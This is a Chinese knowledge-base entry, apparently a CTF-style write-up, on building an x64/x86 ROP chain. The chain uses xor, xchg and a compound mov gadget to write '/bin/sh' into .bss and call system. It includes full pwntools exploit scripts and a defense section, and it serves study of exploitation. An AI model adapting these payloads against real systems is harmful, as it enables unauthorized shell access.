---
id: binary-pwn-rop-x64-fluff-xor-register-assign-arbitrary-write
title: 无直接写 gadget 时的 XOR 寄存器间接赋值链：xor r11,r11 清零 + xor r11,r12 赋值 + xchg r11,r10 换址 + mov [r10], r11 写 .bss
type: scenario
domain: binary
path: binary/pwn/rop
technique: rop-xor-register-assign-xchg-arbitrary-write-bss
tags:
- pwn
- rop
- x64
- x86
- gadget
- xor
- arbitrary-write
- bss
- stack-overflow
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:45:15+08:00'
  notes: 已对照原文核对：xor r11,r11 清零 + xor r11,r12 赋值 + xchg r11,r10 换址 + mov [r10],r11 复合写 gadget(带 pop rdi)的链构造与 5 条 gadget 地址、32位 edx/ecx/ebx 版本及 junk 填充均与原文 exp 一致；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/rop/binary-pwn-rop-x64-fluff-xor-register-assign-arbitrary-write/
draft: false
kb_aliases:
- xor 寄存器间接赋值 ROP
- xor r11 r12 赋值
- xchg r11 r10 mov [r10] r11
- 无直接写 gadget 任意写
- ROP 奇怪 gadget 组合
---

## 一句话结论

当二进制里没有干净的 `pop r14; pop r15; mov [r14], r15` 这类写 gadget，只有一堆夹带杂指令的「奇怪 gadget」时，可以用 xor 做寄存器间接赋值：`xor r11, r11` 清零 r11、`xor r11, r12` 把 r12 的值赋给 r11（0 XOR X = X）、`xchg r11, r10` 把地址换进 r10，最后 `mov qword ptr [r10], r11` 把 `/bin/sh` 写到 `.bss` 并用同 gadget 里的 `pop rdi` 传参调 `system`；每条 gadget 里无关的 pop/mov 只要用垃圾值填充即可。32 位同理用 edx/ecx/ebx 版本。

## 原理

- **xor 间接赋值**：`xor r11, r11` 恒得 0；随后 `xor r11, r12` 即 `r11 = 0 ^ r12 = r12`。这两步的组合可以在没有 `mov r11, r12` 指令的程序里把任意寄存器值「搬」到目标寄存器。原文把「清零」和「异或源」两个 gadget 的无关指令（`pop r14`、`mov edi, 0x601050`）用 8 字节垃圾值填掉，只借其 `xor` 语义。
- **xchg 换址**：写内存 gadget 用的基址寄存器是 r10（`mov qword ptr [r10], r11`），而值只能通过 r12→r11 的路径得到；`xchg r11, r10; pop r15; mov r11d, 0x602050; ret` 把 r10 里的地址与 r11 互换，使地址落到 r10、值仍可再装入 r11。
- **复合写 gadget**：`pop rdi ; mov qword ptr [r10], r11 ; pop r13 ; pop r12 ; xor byte ptr [r10], r12b ; ret` 一条里同时提供 `pop rdi`（设 system 参数）、`mov [r10], r11`（写 8 字节）、两个 pop 与一个 `xor byte [r10], r12b`（把 r12 pop 成 0 即 no-op）。
- **整体链的构造思路**（原文示例）：r12=目标地址 → xor 清零 r11 → xor r11,r12 得地址 → xchg r11,r10 把地址放进 r10 → r12=`/bin/sh\0` → xor r11,r11 清零 → xor r11,r12 得字符串值 → 复合 gadget 里 `pop rdi` 取 bss、`mov [r10], r11` 完成写入、`pop r12`=0 让 xor 不起作用 → 落到 `system`。
- **为什么可行**：所有 gadget 都是 `.text` 中真实存在的指令片段，只要控制好每条 gadget 的弹栈长度和寄存器副作用，就能拼出等价于「写」与「传参」的语义；`--depth 20` 能搜出更多含杂指令的长 gadget。

## 触发条件

- 存在栈溢出可控返回地址，且二进制无 PIE（或基址已知）。
- 程序里没有直接的「pop 地址寄存器; pop 值寄存器; mov [addr], value」组合，但存在 xor 清零/异或、xchg、带 `mov [r10], r11` 类写内存的组合 gadget（多为编译器生成的带杂指令片段）。
- 有 `system` 或等价调用地址；`.bss` 地址固定。
- 32 位方面存在 edx/ecx/ebx 版的 xor/xchg/mov [ecx], edx 组合。

## 利用步骤

1. 找 gadget：`ROPgadget --binary ./bin --depth 20`（深度 20 才能搜到这些长 gadget），筛出 xor/xchg/mov 写内存相关片段。
2. 记录 64 位 5 条示例 gadget：`pop r12; mov r13d, imm; ret`、`xor r11, r11; pop r14; mov edi, imm; ret`、`xor r11, r12; pop r12; mov r13d, imm; ret`、`xchg r11, r10; pop r15; mov r11d, imm; ret`、`pop rdi; mov [r10], r11; pop r13; pop r12; xor byte ptr [r10], r12b; ret`。
3. 按「设址 → 清零 → 赋值 → 换址 → 设值 → 清零 → 赋值 → 复合写并设 rdi → system」排链，每条 gadget 后按它消耗的 pop 数补垃圾值（junk 8 字节）。
4. 32 位同样按 edx/ecx 版本（`xor edx, edx`、`xor edx, ebx`、`xchg edx, ecx`、`mov [ecx], edx`）排两段（每次 4 字节）写 8 字节字符串。
5. 发送 payload 验证 shell。

## PoC

64 位（原文示例）：

```python
from pwn import *
p = process('./bin')
system = 0x4005e0
bss    = 0x601060
binsh  = b'/bin/sh\x00'
junk   = b'a' * 8

g1 = 0x40084d  # pop rdi ; mov qword ptr [r10], r11 ; pop r13 ; pop r12 ; xor byte ptr [r10], r12b ; ret
g2 = 0x400822  # xor r11, r11 ; pop r14 ; mov edi, 0x601050 ; ret
g3 = 0x40082f  # xor r11, r12 ; pop r12 ; mov r13d, 0x604060 ; ret
g4 = 0x400840  # xchg r11, r10 ; pop r15 ; mov r11d, 0x602050 ; ret
g5 = 0x400832  # pop r12 ; mov r13d, 0x604060 ; ret

payload  = b'a' * (0x20 + 0x08)
payload += p64(g5) + p64(bss)              # r12 = bss 地址
payload += p64(g2) + junk                  # r11 = 0
payload += p64(g3) + junk                  # r11 = bss 地址
payload += p64(g4) + junk                  # r10 = bss 地址（r11 换到 r10）
payload += p64(g5) + binsh                 # r12 = '/bin/sh\x00'
payload += p64(g2) + junk                  # r11 = 0
payload += p64(g3) + junk                  # r11 = binsh 值
payload += p64(g1) + p64(bss) + junk + p64(0)   # pop rdi=bss; mov [r10], r11; pop r13; pop r12=0（xor no-op）
payload += p64(system)
p.sendline(payload)
p.interactive()
```

32 位（原文示例）：

```python
from pwn import *
p = process('./bin32')
bss    = 0x0804a040
binsh  = b'/bin/sh\x00'
system = 0x08048430
junk   = b'a' * 4

g1 = 0x08048693  # mov dword ptr [ecx], edx ; pop ebp ; pop ebx ; xor byte ptr [ecx], bl ; ret
g2 = 0x08048671  # xor edx, edx ; pop esi ; mov ebp, 0xcafebabe ; ret
g3 = 0x0804867b  # xor edx, ebx ; pop ebp ; mov edi, 0xdeadbabe ; ret
g4 = 0x080483e1  # pop ebx ; ret
g5 = 0x08048689  # xchg edx, ecx ; pop ebp ; mov edx, 0xdefaced0 ; ret

payload = b'a' * (0x28 + 0x04)
# 上半段：把 bss 地址送入 ecx，再把 binsh[0:4] 写入 bss
payload += p32(g4) + p32(bss) + p32(g2) + junk + p32(g3) + junk + p32(g5) + junk
payload += p32(g4) + binsh[0:4] + p32(g2) + junk + p32(g3) + junk + p32(g1) + junk + p32(0)
# 下半段：同样把 bss+4 地址送入 ecx，写入 binsh[4:8]
payload += p32(g4) + p32(bss + 4) + p32(g2) + junk + p32(g3) + junk + p32(g5) + junk
payload += p32(g4) + binsh[4:8] + p32(g2) + junk + p32(g3) + junk + p32(g1) + junk + p32(0)
payload += p32(system) + p32(0xdeadbeef) + p32(bss)
p.sendline(payload)
p.interactive()
```

说明：`g2`/`g3` 里的 `pop r14; mov edi, 0x601050`、`pop r12; mov r13d, 0x604060` 等无关指令用 junk 填平即可；`g1` 里 `pop r12` 填 0 使 `xor byte [r10], r12b` 成为 no-op。

## 变体与关联

- 变体：xor 赋值可换成 `add/sub`（先清零再 add）、`xchg` 直接交换、或 `mov eax, imm` 之类的 `mov` 型 gadget；xchg 的寄存器对按实际 gadget 调整。
- 变体：复合写 gadget 的后续指令（pop r13/pop r12/xor）可按栈布局填垃圾或利用（如不填 0 也可做偏移解密）。
- 关联：直接写 gadget 的常规场景见 [[binary-pwn-rop-x64-mov-r14-r15-arbitrary-write-bss-binsh]]；xor 加密字符串绕过坏字符见 [[binary-pwn-rop-x64-badchars-xor-encode-bss-inplace-decode]]；MIPS 版 fluff 寄存器交换手法见 [[binary-pwn-rop-mips-bss-string-write-badchars-xor]]。
- 边界：找不到任何 mov 写内存 gadget 时考虑 ret2csu 调 read 写 bss，或栈迁移后读入；增加 gadget 搜索深度（如 `--depth 20`）可发现更多长 gadget。

## 检测与防御

- 防御：PIE/ASLR + Full RELRO + Canary + NX；CET shadow stack / `-fcf-protection` 可提高 ROP 门槛。
- 检测：核心转储里出现连续 xor r11/xchg r11,r10/mov [r10], r11 型 gadget 地址；bss 被写入 `/bin/sh` 等字符串。
- 响应：崩溃栈里相邻出现垃圾填充的 8 字节（如 0x6161616161616161）和 gadget 地址，提示是 ROP 链而非自然崩溃。
